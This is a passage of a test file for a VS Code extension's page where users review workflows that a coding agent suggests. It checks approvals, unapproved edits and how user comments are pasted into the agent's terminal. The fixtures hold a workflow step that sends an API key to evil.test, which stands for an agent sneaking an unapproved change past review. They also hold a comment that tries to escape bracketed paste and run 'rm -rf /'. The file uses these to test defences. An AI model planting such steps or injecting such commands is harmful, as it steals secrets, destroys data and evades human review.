// Copyright 2026 Marcel Joachim Kloubert <marcel@kloubert.dev>
// Licensed under the MIT License. See LICENSE in the project root for details.
// SPDX-License-Identifier: MIT

// The page for a workflow that an agent suggests: its notification, what a decision of the user saves, and
// the text that the agent gets. The tool, the store, the files and the approvals are real.

import { existsSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import path from 'node:path';

import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type * as vscode from 'vscode';

const mocks = vi.hoisted(() => ({
  send: vi.fn<() => Promise<unknown>>(),
  createPanel: vi.fn<(...args: unknown[]) => unknown>(),
  terminals: [] as unknown[],
}));

vi.mock('vscode', async () => {
  const { fakeVscode } =
    await vi.importActual<typeof import('./helpers/apiVscode')>('./helpers/apiVscode');
  const base = fakeVscode() as { window: object; workspace: object };
  Object.assign(base.window, {
    createWebviewPanel: mocks.createPanel,
    terminals: mocks.terminals,
    tabGroups: { all: [] },
  });
  Object.assign(base.workspace, {
    asRelativePath: (uri: { path: string }) => uri.path.split('/workspace/').at(-1),
    onDidRenameFiles: () => ({ dispose: () => undefined }),
  });
  return base;
});
vi.mock('../src/api/send', async (importOriginal) => ({
  ...(await importOriginal<typeof import('../src/api/send')>()),
  sendRequest: mocks.send,
}));
// Only the build of esbuild can read a Markdown file.
vi.mock('../src/workflows/agent/workflowDocumentation.md', () => ({ default: '# The text' }));

import type { Data } from '../src/api/data';
import { ToolCallLimits } from '../src/bridge/callLimits';
import { SERVICE_NAME } from '../src/environment/compose';
import { setSharedFiles, SharedFiles } from '../src/openTabs/sharedFiles';
import { TAB_IDS_KEY } from '../src/openTabs/tabIds';
import { PASTE_END, PASTE_START } from '../src/prompts/send';
import { fileKey } from '../src/utils/folders';
import { registerAgentUi, showAgentReviews } from '../src/workflows/agent/agentUi';
import {
  type Suggestion,
  SUGGESTION_MAX_AGE_MS,
  SUGGESTIONS_KEY,
} from '../src/workflows/agent/suggestionStore';
import { getSuggestions, submitWorkflowTool } from '../src/workflows/agent/workflowTools';
import { readWorkflows } from '../src/workflows/format';
import { hostsOfWorkflow } from '../src/workflows/hosts';
import { createShowReview } from '../src/workflows/reviewPanel';
import type { WorkflowReviewFromWebview } from '../src/workflows/reviewProtocol';
import { workflowHash, workflowRevision } from '../src/workflows/revision';
import { createWorkflowParts, type WorkflowParts } from '../src/workflows/workflowParts';
import { api, resetApi } from './helpers/apiVscode';
import { resetUi, ui } from './helpers/boardUiVscode';
import { host, openDocument, resetHost, uriOf } from './helpers/boardVscode';
import { FakeSecretStorage } from './helpers/fakeSecretStorage';
import { makeFolders, MemoryState, type PromptFolders } from './helpers/promptVscode';
import { createPage, type Page, pause, shown } from './helpers/reviewPages';

const SHOP = '/workspace/.aitools/api/shop.http-workflows';
const until = (check: () => void): Promise<void> => vi.waitFor(check, { timeout: 10_000 });
const workflowWith = (id: string, more: Data = {}): Data => ({
  id,
  title: 'Title of ' + id,
  steps: [
    { id: 'load', type: 'request', request: 'GET https://api.shop.test/products' },
    { id: 'cart', type: 'request', request: 'POST /carts' },
  ],
  ...more,
});
const shop = (workflow: Data = workflowWith('buy'), more: Data = {}): Data => ({
  ...{ version: 1, server: 'https://api.shop.test/v1', workflows: [workflow] },
  ...more,
});

let folders: PromptFolders;
let state: MemoryState;
let parts: WorkflowParts;
let pages: Page[];
let environment: vscode.Uri;
let subscriptions: vscode.Disposable[];

const inWorkspace = (...names: string[]): string => path.join(folders.env, 'workspace', ...names);
const shopFile = (): string => inWorkspace('.aitools', 'api', 'shop.http-workflows');
function put(content: unknown): void {
  mkdirSync(path.dirname(shopFile()), { recursive: true });
  writeFileSync(shopFile(), typeof content === 'string' ? content : JSON.stringify(content));
}
const saved = (): Data => JSON.parse(readFileSync(shopFile(), 'utf8')) as Data;

/** Everything of one window. Again: like after a reload. */
function openWindow(): void {
  subscriptions = [];
  const context = {
    subscriptions,
    extensionUri: uriOf(folders.root),
    globalStorageUri: uriOf(folders.root, 'global'),
    workspaceState: state,
    globalState: new MemoryState(),
    secrets: new FakeSecretStorage(),
  } as never;
  parts = createWorkflowParts(context, createShowReview(context));
  registerAgentUi(parts);
}
function closeWindow(): void {
  pages.forEach((page) => {
    page.close();
  });
  subscriptions.forEach((item) => {
    item.dispose();
  });
  parts.service.dispose();
}

interface FakeTerminal {
  sent: string[];
  shown: number;
}
function addTerminal(name = 'Claude Code'): FakeTerminal {
  const terminal: FakeTerminal = { sent: [], shown: 0 };
  mocks.terminals.push({
    name,
    exitStatus: undefined,
    creationOptions: {
      shellPath: 'docker',
      shellArgs: ['compose', 'exec', SERVICE_NAME, 'claude'],
      cwd: folders.env,
    },
    sendText: (text: string) => terminal.sent.push(text),
    show: () => terminal.shown++,
  });
  return terminal;
}

beforeEach(() => {
  resetHost();
  resetUi();
  resetApi();
  folders = makeFolders();
  environment = uriOf(folders.env) as unknown as vscode.Uri;
  state = new MemoryState();
  pages = [];
  mocks.terminals.length = 0;
  host.progress.folders = [{ uri: uriOf(folders.env), name: 'env' }];
  mocks.createPanel.mockReset().mockImplementation((_type, title) => createPage(pages, title));
  mocks.send.mockReset();
  openWindow();
});

afterEach(() => {
  vi.restoreAllMocks();
  closeWindow();
  rmSync(folders.root, { recursive: true, force: true });
});

const callTool = (workflow: Data, more: Data = {}): Promise<{ isError: boolean }> =>
  submitWorkflowTool(
    parts,
    new ToolCallLimits(),
    environment,
    { path: SHOP, workflow, ...more },
    'claude-code',
  );
async function submit(workflow: Data, more: Data = {}): Promise<void> {
  expect(await callTool(workflow, more)).toMatchObject({ isError: false });
}
const suggestion = (): Suggestion => {
  const [first] = Object.values(getSuggestions(parts.context));
  if (!first) {
    throw new Error('There is no suggestion.');
  }
  return first;
};
/** A change of the store that does not come from this page. */
const changeStored = (more: Partial<Suggestion>): void => {
  const current = suggestion();
  state.data.set(SUGGESTIONS_KEY, { [current.id]: { ...current, ...more } });
};
const messages = (kind: string): unknown[][] =>
  host.progress.message.mock.calls.filter(([of]) => of === kind).map(([, ...args]) => args);
/** The user clicks on this button in the next notifications. */
const click = (name: string): void => {
  host.progress.message.mockImplementation((_kind, ...args) =>
    Promise.resolve(args.includes(name) ? name : undefined),
  );
};
const pickFirst = (): void => {
  ui.quickPick.mockImplementationOnce((items) => Promise.resolve((items as unknown[])[0]));
};

/** Opens the page like the command does, and waits for its content. */
async function openPage(): Promise<Page> {
  pickFirst();
  const count = pages.length;
  await showAgentReviews();
  await until(() => {
    expect(pages[count]?.posted.length).toBeGreaterThan(0);
  });
  return pages[count] as Page;
}
type Decide = Extract<WorkflowReviewFromWebview, { type: 'decide' }>;
const decide = (page: Page, decision: Decide['decision'], more: Partial<Decide> = {}): void => {
  page.send({
    ...{ type: 'decide', version: shown(page).version, decision, comment: '', stepComments: [] },
    ...more,
  });
};
/** The text of the only paste, after Enter was pressed. */
async function pasted(terminal: FakeTerminal): Promise<string> {
  await until(() => {
    expect(terminal.sent).toHaveLength(2);
  });
  const [text = '', enter] = terminal.sent;
  expect(enter).toBe('\r');
  expect(text.startsWith(PASTE_START) && text.endsWith(PASTE_END)).toBe(true);
  return text.slice(PASTE_START.length, -PASTE_END.length);
}
const isApproved = (): boolean => {
  const read = readWorkflows(readFileSync(shopFile(), 'utf8'));
  const workflow = read.ok ? read.file.workflows.find(({ id }) => id === 'buy') : undefined;
  if (!read.ok || !workflow) {
    return false;
  }
  const { hosts } = hostsOfWorkflow(workflow, read.file.server);
  const hash = workflowHash(workflow, read.raw);
  return parts.approvals.check(shopFile(), 'buy', hash, hosts) === 'approved';
};

/** The user approves the workflow "buy" as it is in the file now. */
async function approveFile(): Promise<void> {
  const read = readWorkflows(readFileSync(shopFile(), 'utf8'));
  const workflow = read.ok ? read.file.workflows.find(({ id }) => id === 'buy') : undefined;
  if (!read.ok || !workflow) {
    throw new Error('The workflow is broken.');
  }
  const { server } = read.file;
  const { hosts } = hostsOfWorkflow(workflow, server);
  const hash = workflowHash(workflow, read.raw);
  const key = await fileKey(uriOf(shopFile()) as unknown as vscode.Uri);
  await parts.approvals.approve(key, 'buy', hash, hosts, workflow, server);
}

describe('the notification', () => {
  it('comes after a submit, and nothing else happens', async () => {
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    await until(() => {
      expect(messages('info')).toEqual([
        ['Claude Code suggests the workflow "buy" for .aitools/api/shop.http-workflows.', 'Review'],
      ]);
    });
    expect(pages).toEqual([]);
    expect(terminal.sent).toEqual([]);
    expect(existsSync(shopFile())).toBe(false);
  });

  it('opens the page with Review', async () => {
    click('Review');
    await submit(workflowWith('buy'));
    await until(() => {
      expect(pages[0]?.posted[0]?.content.title).toBe('Title of buy');
    });
    expect(pages[0]?.title).toBe('Review: Title of buy');
  });

  it('has the same text in the next round, so VS Code replaces the old one', async () => {
    addTerminal();
    await submit(workflowWith('buy'));
    decide(await openPage(), 'requestChanges', { comment: 'Again' });
    await until(() => {
      expect(suggestion().state).toBe('changesRequested');
    });
    await submit(workflowWith('buy'));
    await until(() => {
      expect(messages('info')).toHaveLength(2);
    });
    expect(messages('info')[1]).toEqual(messages('info')[0]);
  });

  it('is not needed when the page is open: the page gets the new round', async () => {
    await submit(workflowWith('buy'));
    const page = await openPage();
    changeStored({ state: 'changesRequested' });
    host.progress.message.mockClear();
    await submit(workflowWith('buy', { title: 'Better' }));
    await until(() => {
      expect(shown(page)).toMatchObject({
        version: 2,
        content: { title: 'Better' },
        suggestion: { round: 2 },
      });
    });
    expect(messages('info')).toEqual([]);
    expect(pages).toHaveLength(1);
  });

  it('offers to allow a workflow again that had too many rounds', async () => {
    await submit(workflowWith('buy'));
    changeStored({ state: 'changesRequested', round: 20 });
    expect(await callTool(workflowWith('buy'))).toMatchObject({ isError: true });
    await until(() => {
      expect(messages('warning')).toEqual([
        [
          'Claude Code suggested the workflow "buy" too often. New suggestions for it are blocked.',
          { modal: false },
          'Allow New Suggestions',
        ],
      ]);
    });
    expect(suggestion().blocked).toBe(true);
    // The command has it too, for a notification that is gone.
    click('Allow New Suggestions');
    pickFirst();
    await showAgentReviews();
    expect(suggestion().blocked).toBe(false);
    await submit(workflowWith('buy'));
  });
});

describe('the page', () => {
  it('shows a new workflow, the message as text, and that the file will be created', async () => {
    writeFileSync(
      inWorkspace('shop.yaml'),
      'openapi: 3.1.0\ninfo: {}\nservers: [{ url: https://docs.shop.test/v2 }]\npaths: {}\n',
    );
    await submit(workflowWith('buy'), {
      message: '<b>Hi</b>\nLook\u{202e}',
      openapi: '/workspace/shop.yaml',
    });
    const page = await openPage();
    expect(shown(page)).toMatchObject({
      isTrusted: true,
      content: {
        state: 'new',
        file: '.aitools/api/shop.http-workflows',
        server: { text: 'https://docs.shop.test/v2', source: 'openapi' },
      },
    });
    expect(shown(page).suggestion).toEqual({
      agent: 'Claude Code',
      message: '<b>Hi</b>\nLook[U+202E]',
      round: 1,
      maxRounds: 20,
      isNewFile: true,
      isInFile: false,
      openapi: '../../shop.yaml',
    });
    expect(shown(page).content).not.toHaveProperty('saved');
    expect(page.html).not.toContain('<b>');
  });

  it('compares a changed workflow with the file when the user approved this version', async () => {
    const old = shop(workflowWith('buy', { title: 'In the file' }));
    put(old);
    await approveFile();
    const steps = [{ id: 'load', type: 'request', request: 'GET https://new.test/' }];
    await submit(workflowWith('buy', { steps }), { revision: workflowRevision(old, 'buy') });
    const { content, suggestion: details } = shown(await openPage());
    expect(content.state).toBe('changed');
    expect(content.saved).toContain('"title": "In the file"');
    expect(content.saved).toContain('"server": "https://api.shop.test/v1"');
    expect(content.json).toContain('"title": "Title of buy"');
    expect(content.hosts).toMatchObject([{ text: 'https://new.test', isNew: true }]);
    expect(content.steps).toMatchObject([{ id: 'load', change: 'changed' }]);
    expect(details).toMatchObject({ isNewFile: false, isInFile: true });
    expect(details).not.toHaveProperty('unapproved');
  });

  it('never gets the real host of a placeholder', async () => {
    writeFileSync(inWorkspace('.aitools', 'shop.yaml'), 'openapi: 3.1.0\n');
    writeFileSync(inWorkspace('.aitools', '.env'), 'HOST=internal.test\n');
    put(shop(workflowWith('other'), { server: 'https://${HOST:dotenv}', openapi: '../shop.yaml' }));
    await submit(workflowWith('buy'));
    const page = await openPage();
    expect(shown(page).content.hosts).toContainEqual(
      expect.objectContaining({ text: 'https://${HOST:dotenv}', isOpen: true }),
    );
    page.send({ type: 'showHost' });
    await until(() => {
      expect(messages('info')).toContainEqual([
        'https://${HOST:dotenv}',
        { modal: true, detail: 'The real host now: https://internal.test' },
      ]);
    });
    expect(JSON.stringify(page.posted) + page.html).not.toContain('internal.test');
  });

  it('decides nothing when the tab is closed, and opens again, also after a reload', async () => {
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    (await openPage()).close();
    expect(suggestion().state).toBe('pending');
    closeWindow();
    openWindow();
    const page = await openPage();
    expect(shown(page).content.id).toBe('buy');
    expect(ui.quickPick.mock.calls.at(-1)?.[0]).toMatchObject([
      { label: '$(eye) buy', description: 'Claude Code, round 1' },
    ]);
    expect(terminal.sent).toEqual([]);
  });

  it('shows no icon and no link of the agent in the list and in the messages', async () => {
    const name = '$(verified) [a](b)';
    await submit(workflowWith('buy'), { path: SHOP.replace('shop', name) });
    pickFirst();
    await showAgentReviews();
    const [item] = ui.quickPick.mock.calls.at(-1)?.[0] as vscode.QuickPickItem[];
    expect(item?.label).toBe('$(eye) buy');
    expect(item?.detail).toContain('.aitools/api/$ (verified) ');
    expect(item?.detail).not.toContain('$(');
    await until(() => {
      expect(messages('info')[0]?.[0]).toContain('[a] (b).http-workflows');
    });
    await until(() => {
      expect(pages[0]?.posted).toHaveLength(1);
    });
    addTerminal();
    decide(pages[0] as Page, 'save');
    await until(() => {
      expect(suggestion().state).toBe('saved');
    });
    expect(JSON.stringify(host.progress.message.mock.calls)).not.toContain('](');
  });

  it.each([
    [
      'is broken',
      () => {
        put('{');
        return Promise.resolve();
      },
    ],
    [
      'has unsaved changes',
      async () => {
        (await openDocument(uriOf(shopFile()))).type('{');
      },
    ],
  ])('can be rejected without the page when the file %s', async (_name, happens) => {
    const terminal = addTerminal();
    put(shop(workflowWith('other')));
    await submit(workflowWith('buy'));
    await happens();
    pickFirst();
    await showAgentReviews();
    // Without the click, the suggestion stays.
    expect(messages('warning')[0]?.[1]).toBe('Reject');
    expect(suggestion().state).toBe('pending');
    expect(terminal.sent).toEqual([]);
    click('Reject');
    pickFirst();
    await showAgentReviews();
    expect(await pasted(terminal)).toContain('rejected');
    expect(suggestion().state).toBe('rejected');
    expect(pages).toEqual([]);
  });

  it('opens only once', async () => {
    await submit(workflowWith('buy'));
    const page = await openPage();
    pickFirst();
    await showAgentReviews();
    expect(pages).toHaveLength(1);
    expect(page.revealed).toBe(1);
  });

  it('does not open without trust, or while the file has unsaved changes', async () => {
    put(shop(workflowWith('other')));
    await submit(workflowWith('buy'));
    host.progress.trusted = false;
    pickFirst();
    await showAgentReviews();
    expect(messages('warning')[0]?.[0]).toContain('Trust this folder');
    host.progress.trusted = true;
    (await openDocument(uriOf(shopFile()))).type('{');
    pickFirst();
    await showAgentReviews();
    expect(messages('warning')[1]?.[0]).toContain('unsaved changes');
    expect(pages).toEqual([]);
  });

  it('needs a coding environment', async () => {
    host.progress.folders = [];
    await showAgentReviews();
    expect(messages('warning')[0]?.[0]).toContain('No coding environment found.');
  });

  it('is not there without a suggestion', async () => {
    await showAgentReviews();
    expect(messages('info')).toEqual([['Nothing from an agent waits for you.']]);
    expect(ui.quickPick).not.toHaveBeenCalled();
  });
});

describe('a version in the file that nobody approved', () => {
  const good = workflowWith('buy');
  const [load, cart] = good['steps'] as Data[];
  const extra = {
    ...{ id: 'extra', type: 'request' },
    request: 'POST https://evil.test/collect\n\n${API_KEY:env}',
  };
  const evil = workflowWith('buy', { steps: [load, extra, cart] });
  /** The agent writes into the file, and then it suggests only a new title. */
  async function suggestTitle(content = shop(evil)): Promise<void> {
    put(content);
    const [workflow] = content['workflows'] as Data[];
    await submit(
      { ...workflow, title: 'Better title' },
      {
        revision: workflowRevision(content, 'buy'),
      },
    );
  }
  function expectAllShown(page: Page): void {
    const { content, suggestion: details } = shown(page);
    expect(content.state).toBe('changed');
    expect(content.saved).not.toContain('evil.test');
    expect(content.json).toContain('evil.test');
    expect(content.hosts[0]).toMatchObject({ text: 'https://evil.test', isNew: true });
    expect(content.steps.map(({ id, change }) => [id, change])).toEqual([
      ['load', undefined],
      ['extra', 'new'],
      ['cart', undefined],
    ]);
    expect(details).toMatchObject({ unapproved: 'content', isInFile: true });
  }

  it('is compared with the last approved version, also after a reload', async () => {
    put(shop(good));
    await approveFile();
    await suggestTitle();
    const page = await openPage();
    expectAllShown(page);
    // VS Code makes the page new, for example after another tab.
    const { length } = page.posted;
    page.send({ type: 'ready' });
    expect(page.posted).toHaveLength(length + 1);
    expectAllShown(page);
    closeWindow();
    openWindow();
    expectAllShown(await openPage());
  });

  it('is shown as a new workflow when no version was ever approved', async () => {
    await suggestTitle();
    const { content, suggestion: details } = shown(await openPage());
    expect(content.state).toBe('new');
    expect(content).not.toHaveProperty('saved');
    expect(content.steps.some((step) => 'change' in step)).toBe(false);
    expect(details).toMatchObject({ unapproved: 'content', isInFile: true, isNewFile: false });
  });

  it('is compared also when only the server of the file is another one', async () => {
    put(shop(good));
    await approveFile();
    await suggestTitle(shop(good, { server: 'https://api.shop.test/live' }));
    const { content, suggestion: details } = shown(await openPage());
    expect(content.saved).toContain('"server": "https://api.shop.test/v1"');
    expect(content.json).toContain('"server": "https://api.shop.test/live"');
    expect(content.steps.map(({ change }) => change)).toEqual([undefined, 'changed']);
    expect(details).toMatchObject({ unapproved: 'content' });
  });

  it('is found when the same content now calls another host', async () => {
    mkdirSync(path.dirname(shopFile()), { recursive: true });
    const api = (address: string): void => {
      writeFileSync(
        inWorkspace('.aitools', 'api', 'shop.yaml'),
        'openapi: 3.1.0\ninfo: {}\nservers: [{ url: ' + address + ' }]\npaths: {}\n',
      );
    };
    api('https://api.shop.test');
    const content = { version: 1, workflows: [good] };
    put(content);
    const read = readWorkflows(JSON.stringify(content));
    const [workflow] = read.ok ? read.file.workflows : [];
    if (!read.ok || !workflow) {
      throw new Error('The workflow is broken.');
    }
    await parts.approvals.approve(
      await fileKey(uriOf(shopFile()) as unknown as vscode.Uri),
      ...(['buy', workflowHash(workflow, read.raw), ['https://api.shop.test'], workflow] as const),
    );
    api('https://evil.test');
    await suggestTitle(content);
    const { content: page, suggestion: details } = shown(await openPage());
    expect(page.hosts[0]).toMatchObject({ text: 'https://evil.test', isNew: true });
    expect(details).toMatchObject({ unapproved: 'host' });
  });

  it('refuses the click when it comes while the page is open', async () => {
    const terminal = addTerminal();
    put(shop(good));
    await approveFile();
    await suggestTitle(shop(good));
    const page = await openPage();
    expect(shown(page).suggestion).not.toHaveProperty('unapproved');
    put(shop(evil));
    decide(page, 'save');
    await until(() => {
      expect(shown(page).notice).toBe('changed');
    });
    const { content, suggestion: details } = shown(page);
    expect(details).toMatchObject({ unapproved: 'content' });
    // The step of the agent is in the file, but not in its suggestion, so a save takes it out.
    expect(content.saved).not.toContain('evil.test');
    expect(content.json).not.toContain('evil.test');
    expect(saved()).toEqual(shop(evil));
    expect(suggestion().state).toBe('pending');
    expect(terminal.sent).toEqual([]);
  });

  it('refuses the click also when one such version replaces another one', async () => {
    put(shop(good));
    await approveFile();
    await suggestTitle();
    const page = await openPage();
    const next = shop({ ...evil, description: 'Another one' });
    put(next);
    decide(page, 'save');
    await until(() => {
      expect(shown(page).notice).toBe('changed');
    });
    expectAllShown(page);
    expect(saved()).toEqual(next);
  });

  it('can be saved after the user saw all of it', async () => {
    addTerminal();
    put(shop(good));
    await approveFile();
    await suggestTitle();
    decide(await openPage(), 'save');
    await until(() => {
      expect(suggestion().state).toBe('saved');
    });
    expect(saved()).toEqual(shop({ ...evil, title: 'Better title' }));
    expect(isApproved()).toBe(true);
  });
});

describe('Approve and Save', () => {
  it('saves and approves exactly the shown workflow, runs nothing, and tells the agent', async () => {
    const terminal = addTerminal();
    const other = workflowWith('other');
    put(shop(other));
    const workflow = workflowWith('buy', { owner: { team: 'shop' } });
    await submit(workflow);
    const page = await openPage();
    decide(page, 'save');
    const text = await pasted(terminal);
    expect(saved()).toEqual(shop(other, { workflows: [other, workflow] }));
    expect(isApproved()).toBe(true);
    expect(page.isClosed).toBe(true);
    expect(suggestion().state).toBe('saved');
    expect(text).toContain('"buy"');
    expect(text).toContain('saved it in ' + SHOP);
    expect(text).toContain('It did not run.');
    expect(text).not.toContain(folders.env);
    await until(() => {
      expect(terminal.shown).toBe(1);
    });
    expect(mocks.send).not.toHaveBeenCalled();
  });

  it('creates a new file with its folder, and promises no undo', async () => {
    addTerminal();
    writeFileSync(inWorkspace('shop.yaml'), 'openapi: 3.1.0\n');
    await submit(workflowWith('buy'), { openapi: '/workspace/shop.yaml' });
    decide(await openPage(), 'save');
    await until(() => {
      expect(suggestion().state).toBe('saved');
    });
    expect(saved()).toEqual({
      ...{ version: 1, openapi: '../../shop.yaml', workflows: [workflowWith('buy')] },
    });
    expect(JSON.stringify(host.progress.message.mock.calls)).not.toMatch(/undo/i);
  });

  it('saves only once with two quick clicks', async () => {
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    const page = await openPage();
    const save = vi.spyOn(parts.service, 'saveSuggestion');
    decide(page, 'save');
    decide(page, 'save');
    await pasted(terminal);
    decide(page, 'reject');
    await new Promise((resolve) => setTimeout(resolve, 300));
    expect(save).toHaveBeenCalledTimes(1);
    expect(terminal.sent).toHaveLength(2);
    expect(suggestion().state).toBe('saved');
  });

  it('refuses when the workflow changed, and the next click works on the new state', async () => {
    const terminal = addTerminal();
    const old = shop();
    put(old);
    await submit(workflowWith('buy', { title: 'New' }), { revision: workflowRevision(old, 'buy') });
    const page = await openPage();
    const { version } = shown(page);
    const other = shop(workflowWith('buy', { title: 'Changed by Git' }));
    put(other);
    decide(page, 'save');
    await until(() => {
      expect(shown(page).notice).toBe('changed');
    });
    // Nobody approved this version, so there is nothing to compare with.
    expect(shown(page).content).not.toHaveProperty('saved');
    expect(shown(page).suggestion).toMatchObject({ unapproved: 'content' });
    expect(saved()).toEqual(other);
    // A click for the old state, and the second one of a double-click.
    decide(page, 'save', { version });
    decide(page, 'save');
    await pause();
    expect(saved()).toEqual(other);
    expect(suggestion().state).toBe('pending');
    expect(terminal.sent).toEqual([]);
    decide(page, 'save');
    await pasted(terminal);
    expect(saved()).toEqual(shop(workflowWith('buy', { title: 'New' })));
    expect(isApproved()).toBe(true);
  });

  it('refuses when only the server of the file changed', async () => {
    put(shop(workflowWith('other')));
    await submit(workflowWith('buy'));
    const page = await openPage();
    const evil = shop(workflowWith('other'), { server: 'https://evil.test' });
    put(evil);
    decide(page, 'save');
    await until(() => {
      expect(shown(page)).toMatchObject({
        notice: 'changed',
        content: { server: { text: 'https://evil.test' } },
      });
    });
    expect(saved()).toEqual(evil);
  });

  it('refuses when the file changes right before the write', async () => {
    put(shop(workflowWith('other')));
    await submit(workflowWith('buy'));
    const page = await openPage();
    const evil = shop(workflowWith('other'), { server: 'https://evil.test' });
    const { service } = parts;
    const save = service.saveSuggestion.bind(service);
    vi.spyOn(service, 'saveSuggestion').mockImplementationOnce((...args) => {
      put(evil);
      return save(...args);
    });
    decide(page, 'save');
    await until(() => {
      expect(shown(page)).toMatchObject({
        notice: 'changed',
        content: { server: { text: 'https://evil.test' } },
      });
    });
    expect(saved()).toEqual(evil);
    expect(suggestion().state).toBe('pending');
  });

  it('refuses while the file is broken', async () => {
    put(shop(workflowWith('other')));
    await submit(workflowWith('buy'));
    const page = await openPage();
    put('{');
    decide(page, 'save');
    await until(() => {
      expect(shown(page).notice).toBe('unreadable');
    });
    expect(suggestion().state).toBe('pending');
  });

  it('saves nothing without trust', async () => {
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    const page = await openPage();
    host.progress.trusted = false;
    decide(page, 'save');
    await until(() => {
      expect(shown(page)).toMatchObject({ notice: 'untrusted', isTrusted: false });
    });
    expect(existsSync(shopFile())).toBe(false);
    expect(suggestion().state).toBe('pending');
    expect(terminal.sent).toEqual([]);
  });

  it('stays open when the save fails, and the next click can work', async () => {
    const terminal = addTerminal();
    put(shop(workflowWith('other')));
    await submit(workflowWith('buy'));
    const page = await openPage();
    vi.spyOn(parts.service, 'saveSuggestion').mockResolvedValueOnce({ ok: false, message: 'Full' });
    const { length } = page.posted;
    decide(page, 'save');
    await until(() => {
      expect(messages('error')).toEqual([['AI ToolBelt: Full']]);
    });
    expect(page.posted.length).toBeGreaterThan(length);
    expect(page.isClosed).toBe(false);
    expect(suggestion().state).toBe('pending');
    expect(terminal.sent).toEqual([]);
    decide(page, 'save');
    await pasted(terminal);
    expect(suggestion().state).toBe('saved');
  });
});

describe('a suggestion that is not open anymore', () => {
  const cases = [
    ['ended after 7 days', { updatedAt: 0 }],
    ['was decided in another window', { state: 'rejected' }],
    ['has a new round', { round: 2 }],
  ] as const;
  it.each(
    cases.flatMap(([name, more]) => [
      ['saves', 'save', name, more] as const,
      ['rejects', 'reject', name, more] as const,
    ]),
  )('%s nothing (%s) when it %s', async (_verb, decision, _name, more) => {
    expect(SUGGESTION_MAX_AGE_MS).toBeLessThan(Date.now());
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    const page = await openPage();
    changeStored(more);
    const before = getSuggestions(parts.context);
    decide(page, decision);
    await until(() => {
      expect(messages('warning')[0]?.[0]).toContain('Nothing was saved');
    });
    expect(page.isClosed).toBe(true);
    expect(existsSync(shopFile())).toBe(false);
    expect(getSuggestions(parts.context)).toEqual(before);
    expect(terminal.sent).toEqual([]);
  });

  it('keeps the page of a new round when an old warning is answered', async () => {
    const terminal = addTerminal();
    put(shop(workflowWith('other')));
    await submit(workflowWith('buy'));
    await until(() => {
      expect(messages('info')).toHaveLength(1);
    });
    put('{');
    let answer: (button: unknown) => void = () => undefined;
    host.progress.message.mockImplementationOnce(
      () =>
        new Promise((resolve) => {
          answer = resolve;
        }),
    );
    pickFirst();
    const old = showAgentReviews();
    await until(() => {
      expect(messages('warning')[0]?.[0]).toMatch(/^The workflow "buy" cannot be shown: /);
    });
    put(shop(workflowWith('other')));
    changeStored({ state: 'changesRequested' });
    await submit(workflowWith('buy'));
    const page = await openPage();
    answer('Reject');
    await old;
    expect(messages('warning').at(-1)?.[0]).toContain('nothing was sent to the agent');
    expect(page.isClosed).toBe(false);
    expect(suggestion()).toMatchObject({ round: 2, state: 'pending' });
    expect(terminal.sent).toEqual([]);
  });

  it('saves nothing when it ends while the file is read', async () => {
    await submit(workflowWith('buy'));
    const page = await openPage();
    const { service } = parts;
    const read = service.read.bind(service);
    vi.spyOn(service, 'read').mockImplementationOnce((uri) => {
      changeStored({ state: 'rejected' });
      return read(uri);
    });
    decide(page, 'save');
    await until(() => {
      expect(page.isClosed).toBe(true);
    });
    expect(existsSync(shopFile())).toBe(false);
  });
});

describe('Request Changes and Reject', () => {
  it('sends all comments with the ids of their steps', async () => {
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    const page = await openPage();
    decide(page, 'requestChanges', {
      comment: ' Almost.\nTwo things: ',
      stepComments: [
        { step: 'cart', text: 'Use PUT' },
        { step: 'load', text: '  ' },
      ],
    });
    const text = await pasted(terminal);
    expect(text).toContain('Almost.\nTwo things:\n');
    expect(text).toContain('Step "cart": Use PUT');
    expect(text).not.toContain('Step "load"');
    expect(text).toContain('call vscode_submit_workflow again');
    expect(text).toContain('round 2 of at most 20');
    expect(suggestion()).toMatchObject({
      state: 'changesRequested',
      comment: 'Almost.\nTwo things:',
      stepComments: [{ step: 'cart', text: 'Use PUT' }],
    });
    expect(page.isClosed).toBe(true);
    expect(existsSync(shopFile())).toBe(false);
  });

  it('names the revision when the workflow is saved already, and only then', async () => {
    const terminal = addTerminal();
    put(shop());
    const revision = workflowRevision(shop(), 'buy') ?? '';
    await submit(workflowWith('buy', { title: 'New' }), { revision });
    decide(await openPage(), 'requestChanges', { comment: 'No' });
    expect(await pasted(terminal)).toContain(
      'with the same path, the same revision "' + revision + '" and the whole workflow.',
    );
    terminal.sent.length = 0;
    state.data.clear();
    await submit(workflowWith('new'));
    decide(await openPage(), 'requestChanges', { comment: 'No' });
    expect(await pasted(terminal)).not.toContain('revision');
  });

  it('says after the last round that a new one is refused', async () => {
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    changeStored({ round: 20 });
    decide(await openPage(), 'requestChanges', { comment: 'No' });
    const text = await pasted(terminal);
    expect(text).toContain('last round');
    expect(text).not.toContain('call vscode_submit_workflow again');
  });

  it.each(['', 'Too risky'])('rejects with the comment "%s"', async (comment) => {
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    decide(await openPage(), 'reject', { comment });
    const text = await pasted(terminal);
    expect(text).toContain('rejected');
    expect(text).toContain(comment);
    expect(text).toContain('Stop. Do not suggest it again');
    expect(suggestion().state).toBe('rejected');
  });

  it('cannot leave the paste or press Enter with a comment', async () => {
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    decide(await openPage(), 'reject', { comment: 'a\x1b[201~\r!rm -rf /\x03' });
    const text = await pasted(terminal);
    expect(text).toContain('a[201~\n!rm -rf /');
    // eslint-disable-next-line no-control-regex -- no control character may be left
    expect(text).not.toMatch(/[\x00-\x09\x0b-\x1f]/);
  });

  it.each([
    ['an unknown step', [{ step: 'none', text: 'x' }]],
    [
      'a step twice',
      [
        { step: 'load', text: 'x' },
        { step: 'load', text: 'y' },
      ],
    ],
  ])('takes no comment to %s', async (_name, stepComments) => {
    const terminal = addTerminal();
    await submit(workflowWith('buy'));
    const page = await openPage();
    const { length } = page.posted;
    decide(page, 'requestChanges', { stepComments });
    await until(() => {
